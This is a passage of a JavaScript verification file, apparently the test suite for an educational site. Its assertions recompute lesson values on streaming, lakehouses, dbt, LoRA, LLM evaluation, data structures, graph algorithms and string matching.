  { const drops = d => { let mx = -Infinity, wm = -Infinity; const out = []; [...S.EV].sort((a, b) => a.pt - b.pt).forEach(e => { if (Math.floor(e.et / 10) * 10 + 10 <= wm) out.push(e.id); mx = Math.max(mx, e.et); wm = Math.max(wm, mx - d); }); return out; };
    eq('stream drops at delay 5 by hand', sp.drop5, drops(5)); eq('stream drops 0 / 10', [sp.drop0, sp.drop10], [drops(0).length, drops(10).length]); }
  eq('stream windows at delay 5 (count, emit time)', sp.w5, [[5, 17], [5, 28], [4, 0]]);
  eq('stream latency (17−10 + 28−20)/2', sp.lat[1], 7.5);
  eq('stream watermark when clicks 7 and 10 arrive', [sp.wm7, sp.wm10], [13 - 5, 18 - 5]);
  eq('micro-batches cover 16 clicks', sp.batches.reduce((a, b) => a + b, 0), 16);
  eq('append replays batch 3 (2 clicks) / idempotent', [sp.ap, sp.id], [16 + sp.batches[3], 16]);
  const lh = G('lakehouse-table-formats');
  { const snap = v => { const m = new Map(); LK.LOG.slice(0, v + 1).forEach(c => { c.rem.forEach(id => m.delete(id)); c.add.forEach(f => m.set(f.id, f.rows)); }); return [...m.values()].reduce((a, b) => a + b, 0); };
    eq('lakehouse snapshot rows by replay', lh.rows, [0, 1, 2, 3, 4].map(snap)); }
  eq('lakehouse delete removed 20 rows', lh.rows[2] - lh.rows[3], 20);
  eq('lakehouse skipping: 2 files after partition, 1 read, 30 of 30+45+48+75 MB', lh.q, [2, 1, 30, 30 + 45 + 48 + 75]);
  eq('lakehouse live files at v4', lh.live4, ['f4', 'f5', 'f7', 'f8']);
  eq('lakehouse compaction: 1440·0.02 + 1440/200 = 36 s; 12 files; 12·0.02 + 7.2', lh.comp, [1440 * 0.02 + 1440 / 200, Math.ceil(1440 / 128), +(12 * 0.02 + 1440 / 200).toFixed(2)]);
  eq('lakehouse concurrency: disjoint ok, same file conflicts', [lh.ok, lh.bad], [false, true]);
  eq('lakehouse vacuum keeps v3–v4 files', lh.vac, ['f2', 'f3']);
  const db = G('elt-dbt');
  eq('dbt levels', db.lv, [1, 1, 1, 2, 3, 4]);
  eq('dbt build times: serial sum, critical path', [db.ms[0], db.ms[2]], [4 + 2 + 3 + 6 + 8 + 5, 4 + 6 + 8 + 5]);
  eq('dbt 2 threads between bounds', db.ms[1] >= db.ms[2] && db.ms[1] <= db.ms[0], true);
  eq('dbt raw test failures', db.fails, [[103], [106], [105]]);
  eq('dbt staging rows / failures', [db.stg, ...db.ts], [8 - 1 - 1, 0, 0, 0]);
  eq('dbt downstream of stg_customers', db.down, ['fct_orders', 'dim_customers']);
  eq('dbt incremental totals', db.inc, [1000 * 30 * 31 / 2, 1000 + 2000 + 28 * 3000, 30000]);
}

// --- Adapting LLMs and agents: parameter counts from the architecture, memory at 16 / 2 / 0.5 bytes per parameter, the toy update's rank from its singular values, LoRA loss by rank, break-even division, the agent's arithmetic and currency conversion redone, tokens summed, and reliability formulas ---
{
  const G = id => VCS.content[id].G().verify;
  const ft = G('finetune-rag-lora'), d = 4096, P = 32 * (4 * d * d + 3 * d * 11008) + 2 * 32000 * d, l8 = 32 * 2 * 2 * d * 8;
  eq('LoRA model parameters / trainable', [ft.total, ft.l8], [P, l8]);
  eq('LoRA memory full / LoRA / QLoRA', ft.mem, [P * 16, P * 2 + l8 * 16, P * 0.5 + l8 * 16]);
  eq('LoRA toy ΔW has rank 2', [ft.sv[0] > 1, ft.sv[1] > 0.5, ft.sv[2] < 1e-3, ft.sv[3] < 1e-3], [true, true, true, true]);
  eq('LoRA rank 1 plateaus, ranks 2 and 4 fit', [ft.fin[0] > 0.1, ft.fin[1] < 1e-3, ft.fin[2] < 1e-3], [true, true, true]);
  close('LoRA rank-1 residual ≈ σ₂ share', ft.fin[0] / ft.tot, ft.sv[1] ** 2 / (ft.sv[0] ** 2 + ft.sv[1] ** 2), 0.06);
  eq('LoRA toy trainable 2·8·r', ft.tp, [16, 32, 64]);
  eq('prompt break-even 50 M / (5 × 200)', ft.be, 50e6 / (5 * 200));
  const ag = G('ai-agents-tool-calling');
  eq('agent total = 2 × 24.5 + 189', ag.calc, 2 * 24.5 + 189);
  eq('agent EUR = 238 × 0.92', ag.eur, +(238 * 0.92).toFixed(2));
  eq('agent answer quotes both', ag.answer.includes('218.96') && ag.answer.includes('238.00'), true);
  eq('agent input tokens = Σ context', ag.inTok, ag.ctx.reduce((a, b) => a + b, 0));
  eq('agent context grows every call', ag.ctx.every((c, i) => !i || c > ag.ctx[i - 1]), true);
  eq('agent 5 model calls, 5 tool calls; typo run 6 / 6 same answer', [ag.steps, ag.calls, ...ag.typo], [5, 5, 6, 6, true]);
  eq('agent reliability 0.9ⁿ and (1 − 0.1²)ⁿ', ag.rel, [1, 3, 5, 10].map(n => [+(0.9 ** n).toFixed(4), +((1 - 0.01) ** n).toFixed(4)]));
}

// --- Asymptotic analysis: one-second limits checked against their functions, the Big-O witness from the quadratic root, loop counts from closed forms, master-theorem cases from log₂ a, and recurrence values recomputed ---
{
  const as = VCS.content['asymptotic-analysis'].G().verify;
  eq('largest n in 1 s: n, n², n³, 2ⁿ, n!', [as.mx[2], as.mx[4], as.mx[5], as.mx[6], as.mx[7]], [1e9, Math.floor(Math.sqrt(1e9)), 1000, Math.floor(Math.log2(1e9)), 12]);
  eq('n log n limit is maximal', as.mx[3] * Math.log2(as.mx[3]) <= 1e9 && (as.mx[3] + 1) * Math.log2(as.mx[3] + 1) > 1e9, true);
  eq('witness n₀ for c = 4 is ⌈(10 + √120)/2⌉; none for c = 3', [as.w[0], as.w[3]], [Math.ceil((10 + Math.sqrt(120)) / 2), null]);
  eq('witness n₀ for c = 5, 18', [as.w[1], as.w[2]], [Math.ceil((10 + Math.sqrt(140)) / 4), 1]);
  eq('loop counts from closed forms (256, 512)', as.loops, [[256, 512], [256 ** 2, 512 ** 2], [256 * 255 / 2, 512 * 511 / 2], [8, 9], [256 * 8, 512 * 9], [256 ** 3, 512 ** 3]]);
  eq('master cases', as.ms, [[2, 'log n'], [2, 'n log n'], [1, 'n^1.585'], [1, 'n^2.807'], [3, 'n²']]);
  eq('T(1024): binary search, merge sort', [as.t[0], as.t[1]], [11, 1024 * 10 + 1024]);
  eq('ratios ≈ 2^exponent', [Math.abs(as.rat[2] - 3) < 0.05, Math.abs(as.rat[3] - 7) < 0.05, Math.abs(as.rat[4] - 4) < 0.01], [true, true, true]);
}

// --- Vector indexes and LLM evaluation: exact top-k recomputed independently, IVF and HNSW recall/cost sanity, PQ bytes, exact-match vectors derived by hand, F1 and kappa from their formulas, bootstrap mean and interval, sample-size formula and category gates ---
{
  const G = id => VCS.content[id].G().verify, AN = VCS.ann, B = AN.bench();
  const va = G('vector-indexes-ann');
  { const q = B.Q[0], mine = B.X.map((x, i) => [x.reduce((s, v, t) => s + (v - q[t]) ** 2, 0), i]).sort((a, b) => a[0] - b[0]).slice(0, 10).map(x => x[1]);
    eq('ANN brute force matches an independent sort', AN.brute(B.X, q, 10).ids, mine); }
  eq('ANN IVF lists hold every vector once', va.lists, 2000);
  eq('ANN IVF recall and cost rise with nprobe', va.ivf.every((v, i) => !i || (v[0] >= va.ivf[i - 1][0] && v[1] > va.ivf[i - 1][1])), true);
  eq('ANN HNSW ef 10 beats IVF nprobe 4 on recall with fewer distances', va.hn[0][0] > va.ivf[2][0] && va.hn[0][1] < va.ivf[2][1], true);
  eq('ANN HNSW levels shrink upwards, all on level 0', [va.lv[0], va.lv.every((v, i) => !i || v < va.lv[i - 1])], [2000, true]);
  eq('ANN PQ bytes: 16 × 4 and 4 × log2(16) / 8', va.bytes, [64, 2]);
  eq('ANN re-ranking raises PQ recall', va.pq[1] > va.pq[0], true);
  const le = G('llm-evaluation');
  eq('eval exact-match totals from hand-checked items', le.em, [[0, 0, 1, 1, 0, 0, 0, 1, 1, 1, 1, 1, 1, 0, 1, 1, 1, 1, 1, 1].reduce((a, b) => a + b, 0), [1, 0, 0, 0, 0, 1, 0, 1, 0, 1, 0, 1, 1, 1, 0, 0, 1, 1, 0, 1].reduce((a, b) => a + b, 0)]);
  close('eval F1 for “100 °C” vs “100” = 2·0.5·1/1.5', le.f0, 2 * 0.5 * 1 / 1.5, 1e-4);
  close('eval κ judge from p_o, p_e', le.kj[1], (le.kj[0] - 0.665) / (1 - 0.665), 1e-3);
  eq('eval judge agrees more than exact match', le.kj[1] > le.ke[1], true);
  eq('eval position bias counts', le.pw, [17, 8, 9]);
  eq('eval bootstrap mean = (14 − 10)/20 and CI spans 0', [le.bs[0], le.bs[1] < 0 && le.bs[2] > 0], [0.2, true]);
  eq('eval sample size (1.96 + 0.8416)²·2·0.16/Δ²', le.n, [Math.ceil((1.96 + 0.8416) ** 2 * 0.32 / 0.0025), Math.ceil((1.96 + 0.8416) ** 2 * 0.32 / 0.01)]);
  eq('eval gates fact / math / format', le.gate, [false, true, true]);
}

// --- Change data capture and stream sketches: polled versions and ghost rows recounted from the script, LSN boundary arithmetic, lag recurrence, Count-Min sizing and the never-under-count property, an HLL register update read from the hash bits, HLL standard error and merge ---
{
  const G = id => VCS.content[id].G().verify, C = VCS.cdc, K = VCS.skt;
  const vc = G('change-data-capture');
  { const st = {}; C.SCRIPT.forEach(([, op, id, a]) => { if (op === 'd') delete st[id]; else st[id] = a; }); eq('CDC final table from the script', Object.keys(st).map(Number).sort().map(k => `${k}:${st[k].status}/${st[k].amount}`).join(' '), vc.truth); }
  { let seen = 0; C.SCRIPT.forEach(([t, op, id], j) => { const nx = C.SCRIPT.find((s, m) => m > j && s[2] === id), pt = Math.ceil(t / 5) * 5; if (op !== 'd' && pt <= 20 && (!nx || nx[0] > pt)) seen++; }); eq('CDC polling every 5 s sees versions that survive to a poll', vc.seen5[0], seen); }
  eq('CDC ghost rows are exactly the deleted ids', vc.seen5[2], C.SCRIPT.filter(s => s[1] === 'd').map(s => s[2]));
  eq('CDC changes and LSN range', [vc.seen5[1], vc.lsn], [16, [1000, 1000 + 15 * 8]]);
  eq('CDC hand-off overlap and gap = 24 / 8', [vc.hand[1][0], vc.hand[2][0]], [24 / 8, 24 / 8]);
  eq('CDC key partitioning keeps order', [vc.part[0], vc.part[1]], [0, true]);
  eq('CDC outbox applies each order once', vc.dv[3], 1000);
  { let q = 0, pk = 0, at = 0; [80, 90, 100, 150, 220, 260, 240, 180, 120, 90, 70, 60, 60, 70, 80, 90, 80, 70, 60, 60].forEach((r, t) => { q = Math.max(0, q + r - 140); if (q > pk) { pk = q; at = t; } }); eq('CDC lag recurrence peak', [vc.lag[0], vc.lag[1]], [pk, at]); }
  const vs = G('stream-sketches');
  eq('sketch Count-Min width ⌈e/0.01⌉, depth ⌈ln e⁴⌉, bytes', [Math.ceil(Math.E / 0.01), Math.ceil(Math.log(1 / Math.exp(-4)) - 1e-9), vs.bytes], [272, 4, 272 * 4 * 4]);
  eq('sketch bound εN = e/272 · 20 000', vs.bound, Math.round(Math.E / 272 * 20000));
  { const S = K.stream(), ex = K.exact(S), T = K.build(S, 100, 3); let under = 0; ex.forEach((c, x) => { if (K.query(T, x) < c) under++; }); eq('sketch Count-Min never under-counts (100 × 3)', under, 0); }
  eq('sketch no heavy hitter missed', vs.hh[3], 0);
  { const b = K.bits(K.hash(1999, 7)); eq('sketch HLL register and rank from the hash bits', vs.upd, [parseInt(b.slice(0, 4), 2), b.indexOf('1', 4) - 4 + 1]); }
  close('sketch HLL standard error 1.04/√1024', 1.04 / Math.sqrt(1024), 0.0325, 1e-9);
  eq('sketch HLL 100 000 within 3 standard errors', Math.abs(vs.est[1] - 1e5) / 1e5 < 3 * 0.0325, true);
  eq('sketch merged union within 3 % of 50 000', Math.abs(vs.merge - 50000) / 50000 < 0.03, true);
  eq('sketch error falls with registers', vs.curve.every((c, i) => !i || c[1] < vs.curve[i - 1][1]), true);
}

// --- Core data structures: list operations against array splicing, Floyd's meeting point and cycle facts by brute force, postfix value against direct arithmetic, next-greater and window maxima by brute force, ring-buffer index formula, heap validity and sorted extraction, top-k against a sort, union–find components against graph search ---
{
  const G = id => VCS.content[id].G().verify, C = VCS.core;
  const ll = G('linked-lists');
  { const a = [3, 8, 5, 1, 9]; const b = a.slice(); b.splice(2, 0, 7); const c = a.slice(); c.splice(2, 1); eq('list insert/delete/reverse = array splice', [ll.ins, ll.del, ll.rev], [b, c, a.slice().reverse()]); eq('list middle = element ⌊n/2⌋', ll.mid, a[a.length >> 1]); }
  { /* 1..8, node 8 points back to node 3: tail μ = 2, loop λ = 6; brute-force first repeated node and the meeting step */
    const nxt = v => v === 8 ? 3 : v + 1, seen = new Set(); let v = 1; while (!seen.has(v)) { seen.add(v); v = nxt(v); }
    let s = 1, f = 1, k = 0; do { s = nxt(s); f = nxt(nxt(f)); k++; } while (s !== f);
    eq('Floyd meet / steps / start / μ / λ by brute force', ll.floyd, [s, k, v, [...seen].indexOf(v), seen.size - [...seen].indexOf(v)]); }
  { const L = C.list([1, 2, 3, 4, 5]); eq('Floyd finds no cycle on a plain list', C.floyd(L).cycle, false); eq('middle of 10 nodes is the 6th (second middle)', C.middle(C.list([1, 2, 3, 4, 5, 6, 7, 8, 9, 10])), 6); }
  const sq = G('stacks-queues');
  eq('brackets: {[()()]} ok, ([)] fails at index 2', sq.b, [true, false, 2]);
  eq('shunting-yard postfix', sq.post, '3 4 2 * 1 5 - 2 3 ^ ^ / +');
  close('postfix value = 3 + 4·2 / (1 − 5)^(2^3)', sq.val, 3 + 4 * 2 / Math.pow(1 - 5, Math.pow(2, 3)), 1e-12);
  { const e = C.evalPostfix(C.toPostfix('(7 - 2) * 3 + 8 / 4').out).value; eq('(7 − 2) × 3 + 8 / 4 = 17', e, 17); const r = C.evalPostfix(C.toPostfix('2 ^ 3 ^ 2').out).value; eq('^ is right-associative: 2^3^2 = 512', r, 512); const l = C.evalPostfix(C.toPostfix('20 - 5 - 3').out).value; eq('− is left-associative: 20 − 5 − 3 = 12', l, 12); }
  { const a = [4, 1, 6, 3, 2, 8, 5]; eq('next greater by brute force', sq.ng, a.map((x, i) => { const j = a.findIndex((y, k) => k > i && y > x); return j < 0 ? -1 : a[j]; })); eq('monotonic stack: n pushes, pops = answered items', sq.ops, [a.length, sq.ng.filter(x => x >= 0).length]); }
  { let head = 0, size = 0; const exp = [['e'], ['e'], ['e'], ['d'], ['e'], ['e'], ['e'], ['d']].map(o => { if (o[0] === 'e') { if (size < 4) size++; } else if (size) { head = (head + 1) % 4; size--; } return [head, (head + size) % 4, size]; }); eq('ring buffer head / tail = (head + size) mod 4 / size', sq.ring, exp); }
  { const a = [3, 1, 4, 1, 5, 9, 2, 6, 5, 3], k = 3; eq('window maxima by brute force', sq.wm, a.slice(0, a.length - k + 1).map((_, i) => Math.max(...a.slice(i, i + k)))); eq('deque ops ≤ 2n, naive = (n − k + 1)·k', [sq.wops[0] <= 2 * a.length, sq.wops[1]], [true, (a.length - k + 1) * k]); }
  const bh = G('binary-heaps');
  { const isHeap = h => h.every((v, i) => !i || h[Math.floor((i - 1) / 2)] <= v), drain = h0 => { let h = h0, out = []; while (h.length) { const r = C.heapPop(h); out.push(r.top); h = r.h; } return out; };
    eq('built heap is a valid min-heap holding the same items', [isHeap(bh.built), bh.built.slice().sort((a, b) => a - b)], [true, [1, 2, 3, 4, 5, 6, 7, 8, 9]]);
    eq('insert 0 → valid heap with 0 at the root, 3 swaps (depth of index 9)', [isHeap(bh.ins[0]), bh.ins[0][0], bh.ins[1]], [true, 0, Math.floor(Math.log2(10))]);
    eq('extract-min returns 1 and leaves a valid heap', [bh.pop[0], isHeap(bh.pop[1]), bh.pop[1].length], [1, true, 8]);
    eq('draining the heap sorts it', drain(bh.built), [1, 2, 3, 4, 5, 6, 7, 8, 9]);
    const big = C.rand(1000, 100000), B = C.buildHeap(big).h; eq('1 000 random: build is a heap; drain = sort', [isHeap(B), JSON.stringify(drain(B)) === JSON.stringify(big.slice().sort((a, b) => a - b))], [true, true]);
    eq('bottom-up build does fewer swaps than inserts (random, reverse-sorted)', [bh.rand[0] < bh.rand[1], bh.rev[0] < bh.rev[1]], [true, true]);
    eq('bottom-up swaps ≤ n − 1 (sum of heights bound)', bh.rand[0] <= 999 && bh.rev[0] <= 999, true);
    eq('top-5 = sorted top 5', bh.top, bh.sortedTop); }
  const uf = G('union-find');
  { const ops = [[0, 1], [2, 3], [1, 3], [4, 5], [6, 7], [5, 7], [3, 7]], adj = Array.from({ length: 8 }, () => []); ops.forEach(([a, b]) => { adj[a].push(b); adj[b].push(a); });
    const comp = new Array(8).fill(-1); let c = 0; for (let s = 0; s < 8; s++) if (comp[s] < 0) { const st = [s]; comp[s] = c; while (st.length) { const v = st.pop(); adj[v].forEach(w => { if (comp[w] < 0) { comp[w] = c; st.push(w); } }); } c++; }
    const roots = uf.parent.map((_, i) => { let x = i; while (uf.parent[x] !== x) x = uf.parent[x]; return x; });
    eq('DSU sets = graph components (one set)', [new Set(roots).size, c], [1, 1]);
    eq('rank-based depth ≤ log₂ 8', Math.max(...uf.depth) <= 3, true); }
  eq('find(7): root 0, 2 hops, then parent[7] = 0', uf.find7, [0, 2, 0]);
  eq('naive chain of 8: node 0 at depth 7', uf.chain, 7);
  { const [n, c1, r, b, d] = uf.cmp; eq('DSU hops: both ≤ rank ≤ naive, compression ≤ naive, depth with both ≤ log₂ 2000', [b <= r, r < n, c1 < n, d <= Math.floor(Math.log2(2000))], [true, true, true, true]); }
}

// --- Graph algorithms: BFS distances against Floyd–Warshall, the DFS parenthesis theorem, bipartite colouring validity, maze routes against a relaxation search, topological orders against all 7! permutations, earliest starts by recursion, SCCs against transitive closure, bridges and articulation points by deletion ---
{
  const G = id => VCS.content[id].G().verify, T = VCS.gt;
  const closure = g => { const R = Array.from({ length: g.n }, (_, i) => Array.from({ length: g.n }, (_, j) => i === j)); g.edges.forEach(([u, v]) => { R[u][v] = true; if (!g.directed) R[v][u] = true; }); for (let k = 0; k < g.n; k++) for (let i = 0; i < g.n; i++) for (let j = 0; j < g.n; j++) if (R[i][k] && R[k][j]) R[i][j] = true; return R; };
  const fw = g => { const D = Array.from({ length: g.n }, (_, i) => Array.from({ length: g.n }, (_, j) => i === j ? 0 : Infinity)); g.edges.forEach(([u, v]) => { D[u][v] = 1; if (!g.directed) D[v][u] = 1; }); for (let k = 0; k < g.n; k++) for (let i = 0; i < g.n; i++) for (let j = 0; j < g.n; j++) if (D[i][k] + D[k][j] < D[i][j]) D[i][j] = D[i][k] + D[k][j]; return D; };
  const gtv = G('graph-traversal'), U = T.U();
  eq('BFS distances = Floyd–Warshall on unit weights', gtv.dist, fw(U)[0].map(x => x === Infinity ? -1 : x));
  eq('BFS path to 5 has dist[5] edges and uses real edges', [gtv.path.length - 1, gtv.path.slice(1).every((v, k) => U.adj[gtv.path[k]].includes(v))], [gtv.dist[5], true]);
  eq('BFS visits by non-decreasing distance', gtv.order.every((v, k) => !k || gtv.dist[gtv.order[k - 1]] <= gtv.dist[v]), true);
  { const d = gtv.d, f = gtv.f, ok = d.every((_, u) => d.every((_, v) => u === v || f[u] < d[v] || f[v] < d[u] || (d[u] < d[v] && f[v] < f[u]) || (d[v] < d[u] && f[u] < f[v]))); eq('DFS parenthesis theorem; times are 1…2V', [ok, [...d, ...f].sort((a, b) => a - b).join()], [true, Array.from({ length: 16 }, (_, i) => i + 1).join()]); }
  eq('back edges = E − (V − components) (cycle rank)', gtv.back, U.edges.length - (U.n - gtv.comps));
  { const bp = T.bipartite(U); eq('bipartite colouring: every edge crosses; adding 1–2 makes triangle 0–1–2', [U.edges.every(([u, v]) => bp.col[u] !== bp.col[v]), gtv.bip], [true, [true, false]]); }
  { const M = T.grid(T.MAZE), cells = []; M.rows.forEach((r, y) => [...r].forEach((c, x) => { if (c !== '#') cells.push([y, x]); }));
    const D = new Map(cells.map(c => [c.join(), Infinity])); D.set(M.S.join(), 0); let ch = true; while (ch) { ch = false; cells.forEach(([y, x]) => [[0, 1], [1, 0], [0, -1], [-1, 0]].forEach(([a, b]) => { const k = (y + a) + ',' + (x + b); if (D.has(k) && D.get(y + ',' + x) + 1 < D.get(k)) { D.set(k, D.get(y + ',' + x) + 1); ch = true; } })); }
    const gd = T.gridDfs(M), adjOk = gd.path.slice(1).every((c, k) => Math.abs(c[0] - gd.path[k][0]) + Math.abs(c[1] - gd.path[k][1]) === 1 && M.open(c[0], c[1]));
    eq('maze: BFS route = relaxation shortest; DFS route valid and longer', [gtv.maze[0], adjOk, gtv.maze[2] >= gtv.maze[0]], [D.get(M.T.join()), true, true]); }
  const ts = G('topological-sort'), A = T.DAG();
  { const perms = a => a.length < 2 ? [a] : a.flatMap((x, i) => perms([...a.slice(0, i), ...a.slice(i + 1)]).map(p => [x, ...p])), all = perms([0, 1, 2, 3, 4, 5, 6]), ok = all.filter(p => T.isTopo(A, p));
    eq('5 topological orders out of 7! = 5040 permutations; both outputs among them', [all.length, ok.length, ts.count, ok.some(p => p.join() === ts.kahn.join()), ok.some(p => p.join() === ts.dfs.join())], [5040, 5, 5, true, true]); }
  { const cyc = T.graph(7, A.edges.concat([[6, 3]]), true), R = closure(cyc), onCycle = [...Array(7).keys()].filter(v => cyc.adj[v].some(w => R[w][v])), down = [...Array(7).keys()].filter(v => onCycle.some(c => R[c][v]));
    eq('stuck tasks = cycle members and everything downstream', ts.stuck, down); }
  { const dur = T.TASK.dur, pred = v => A.edges.filter(e => e[1] === v).map(e => e[0]), es = v => Math.max(0, ...pred(v).map(u => es(u) + dur[u])), E2 = [...Array(7).keys()].map(es);
    eq('earliest starts by recursion; length = 11 = schema+API+tests+docs+release', [ts.es, ts.span, ts.crit.reduce((s, v) => s + dur[v], 0)], [E2, Math.max(...E2.map((s, v) => s + dur[v])), ts.span]); }
  const sb = G('scc-bridges'), Dg = T.D();
  { const R = closure(Dg), grp = []; const seen = new Set(); for (let v = 0; v < 8; v++) if (!seen.has(v)) { const g = [...Array(8).keys()].filter(w => R[v][w] && R[w][v]); g.forEach(w => seen.add(w)); grp.push(g); }
    const norm = a => a.map(g => g.join()).sort().join('|'); eq('SCCs = mutual reachability (closure); Tarjan agrees', [norm(sb.scc), norm(sb.tarjan)], [norm(grp), norm(grp)]);
    const C = T.graph(4, sb.cond, true); eq('condensation is acyclic (Kahn outputs all 4)', T.kahn(C).order.length, 4); }
  { const N = T.NET(), comps = (n, es, drop) => { const p = [...Array(n).keys()], f = x => p[x] === x ? x : (p[x] = f(p[x])); es.forEach(([u, v]) => { if (u !== drop && v !== drop) p[f(u)] = f(v); }); return new Set([...Array(n).keys()].filter(v => v !== drop).map(f)).size; };
    const base = comps(9, N.edges, -1), art = [...Array(9).keys()].filter(v => comps(9, N.edges, v) > base), br = N.edges.filter(e => comps(9, N.edges.filter(x => x !== e), -1) > base);
    eq('bridges and articulation points by deletion (union–find recount)', [sb.bridges, sb.art], [br, art]);
    const N2 = T.graph(9, N.edges.concat([[2, 7]])), c2 = T.cuts(N2); eq('with link 2–7: no bridges, no articulation points', [c2.bridges.length, c2.art.length], [0, 0]); }
}

// --- Algorithm techniques: binary search against indexOf and counts, capacity by trying every value, pair/window/subarray answers by brute force, n-queens by permutations, subsets by bitmask, interval and knapsack optima by exhaustion, Huffman cost, Kraft equality, prefix-freeness and the entropy bound ---
{
  const G = id => VCS.content[id].G().verify, Q = VCS.tq;
  const bs = G('binary-search'), A = Q.SORTED, D = Q.DUPES, W = Q.PARCELS;
  eq('binary search index = indexOf; insertion point = count of smaller', [bs.find[0], bs.miss[0]], [A.indexOf(72), A.filter(x => x < 40).length]);
  eq('probes within ⌊log₂ n⌋ + 1', Math.max(bs.find[1], bs.miss[1]) <= Math.floor(Math.log2(A.length)) + 1, true);
  eq('bounds = counts of < 3, ≤ 3, < 6', bs.bounds, [D.filter(x => x < 3).length, D.filter(x => x <= 3).length, D.filter(x => x < 6).length]);
  { let c = Math.max(...W); while (Q.tripsNeeded(W, c) > 3) c++; eq('min capacity = first c with ≤ 3 trips (linear scan)', bs.cap, c); eq('tests ≤ ⌈log₂(range)⌉ + 1', bs.tests <= Math.ceil(Math.log2(W.reduce((s, x) => s + x, 0) - Math.max(...W) + 1)) + 1, true); }
  const tp = G('two-pointers-prefix-sums'), R = Q.ARR, C = [3, 4, -7, 1, 3, 3, 1, -4];
  eq('pair indices sum to 61', A[tp.pair[0]] + A[tp.pair[1]], 61);
  { const s = 'abcabcbbxyzab'; let best = 0; for (let i = 0; i < s.length; i++) for (let j = i; j < s.length; j++) if (new Set(s.slice(i, j + 1)).size === j - i + 1) best = Math.max(best, j - i + 1); eq('longest unique window by brute force', tp.unique.length, best); }
  { let best = Infinity; for (let i = 0; i < R.length; i++) for (let j = i; j < R.length; j++) if (R.slice(i, j + 1).reduce((a, b) => a + b, 0) >= 15) best = Math.min(best, j - i + 1); eq('shortest window ≥ 15 by brute force', tp.win[1], best); }
  eq('range sum a[2..6] directly', tp.range, R.slice(2, 7).reduce((a, b) => a + b, 0));
  { let n = 0; for (let i = 0; i < C.length; i++) for (let j = i; j < C.length; j++) if (C.slice(i, j + 1).reduce((a, b) => a + b, 0) === 7) n++; eq('subarrays with sum 7 by brute force', tp.count, n); }
  eq('2-D rectangle directly', tp.rect, 6 + 3 + 2 + 0);
  const bt = G('backtracking');
  { const perms = a => a.length < 2 ? [a] : a.flatMap((x, i) => perms([...a.slice(0, i), ...a.slice(i + 1)]).map(p => [x, ...p])), ok = p => p.every((c, i) => p.every((d, j) => i === j || Math.abs(c - d) !== Math.abs(i - j)));
    eq('n-queens counts by permutations (n = 4, 6) and known 92 for n = 8', [bt.q4[0], bt.q6[0], bt.q8[0]], [perms([0, 1, 2, 3]).filter(ok).length, perms([0, 1, 2, 3, 4, 5]).filter(ok).length, 92]);
    eq('first 4-queens board is valid', ok(bt.q4[1]), true);
    eq('unpruned placements = Σ nᵏ', [bt.q4[3], bt.q6[2]], [4 + 16 + 64 + 256, [1, 2, 3, 4, 5, 6].reduce((s, k) => s + Math.pow(6, k), 0)]); }
  { const a = [10, 9, 8, 7, 6, 5, 3], sols = []; for (let m = 1; m < 128; m++) { const s = a.filter((_, i) => m >> i & 1); if (s.reduce((x, y) => x + y, 0) === 15) sols.push(s.join()); } eq('subsets summing to 15 by bitmask', bt.subsets.map(s => s.join()).sort(), sols.sort()); eq('full include/exclude tree = 2⁸ − 1', bt.nodes[1], 255); }
  const gh = G('greedy-huffman');
  eq('greedy intervals = exhaustive optimum; earliest start worse', [gh.intervals[0].length, gh.intervals[1], gh.intervals[2] < gh.intervals[1]], [gh.intervals[1], 4, true]);
  { const best = [0]; for (let v = 1; v <= 6; v++) best[v] = Math.min(...[1, 3, 4].filter(c => c <= v).map(c => best[v - c] + 1)); eq('coins: greedy 3, optimum 2 (independent DP)', [gh.coins[0].length, gh.coins[1].length], [3, best[6]]); }
  { const it = Q.ITEMS; let best = 0; for (let m = 0; m < 8; m++) { let w = 0, v = 0; it.forEach((x, i) => { if (m >> i & 1) { w += x[1]; v += x[2]; } }); if (w <= 50) best = Math.max(best, v); } eq('knapsack: fractional 240, 0/1 optimum by subsets, greedy 0/1 160', gh.knap, [60 + 100 + 120 * 20 / 30, best, 160]); }
  { const code = gh.code, F = Object.fromEntries(Q.FREQ), syms = Object.keys(code), cost = syms.reduce((s, c) => s + F[c] * code[c].length, 0), n = Q.FREQ.reduce((s, x) => s + x[1], 0), H = -Q.FREQ.reduce((s, [, f]) => s + f / n * Math.log2(f / n), 0);
    eq('Huffman cost = Σ f·len = sum of merge weights (14+25+30+55+100)', [gh.bits[0], cost], [224, 14 + 25 + 30 + 55 + 100]);
    eq('prefix-free and Kraft sum = 1', [syms.every(a => syms.every(b => a === b || !code[b].startsWith(code[a]))), syms.reduce((s, c) => s + Math.pow(2, -code[c].length), 0)], [true, 1]);
    eq('entropy bound H ≤ L < H + 1', H <= cost / n && cost / n < H + 1, true); close('entropy value', gh.H, H, 1e-4);
    eq('“face” decodes back', gh.back, 'face'); }
}

// --- Algorithm techniques II: bits against string/arithmetic definitions, matches against indexOf scans and a brute-force border search, gcd/inverse/power/primes against BigInt and trial division, Fenwick and sparse-table answers against direct loops, geometry against brute-force hull membership and a Monte-Carlo-free area check by triangulation ---
{
  const G = id => VCS.content[id].G().verify, Q = VCS.tqb;
  const bm = G('bit-manipulation');
  eq('−44 in 8 bits = (256 − 44) in binary', bm.neg, (256 - 44).toString(2).padStart(8, '0'));
  eq('x & (x−1) = x minus its lowest power of two; x & −x = largest power of two dividing x', [bm.lowclear, bm.low], [44 - 4, [1, 2, 4, 8, 16, 32].filter(p => 44 % p === 0).pop()]);
  eq('popcount = count of "1" characters', bm.pop, (44).toString(2).split('').filter(c => c === '1').length);
  { const cnt = {}; [4, 7, 2, 7, 4, 9, 2].forEach(v => cnt[v] = (cnt[v] || 0) + 1); eq('XOR result = value with odd count', bm.single, +Object.keys(cnt).find(k => cnt[k] % 2)); }
  { const sub = []; for (let s = 15; s >= 0; s--) if ((s | 11) === 11) sub.push(s); eq('sub-masks = all s ⊆ 1011 by filtering 0..15', bm.sub, sub); }
  eq('Gray neighbours differ in exactly one bit and cover 0..7', bm.gray.every((g, i) => i === 0 || (g ^ bm.gray[i - 1]).toString(2).split('').filter(c => c === '1').length === 1) && new Set(bm.gray).size === 8, true);
  eq('shifts: −16 >> 2 = floor(−16/4); −1 >>> 28 = 2⁴ − 1', bm.shifts, [Math.floor(-16 / 4), 15]);
  const sm = G('string-matching'), T = Q.TEXT, P = Q.PAT;
  { const hits = []; for (let i = T.indexOf(P); i >= 0; i = T.indexOf(P, i + 1)) hits.push(i); eq('KMP, naive, Rabin–Karp and Z hits = indexOf scan', [sm.hits, sm.naive[0], sm.rk[0], sm.z], [hits, hits, hits, hits]); }
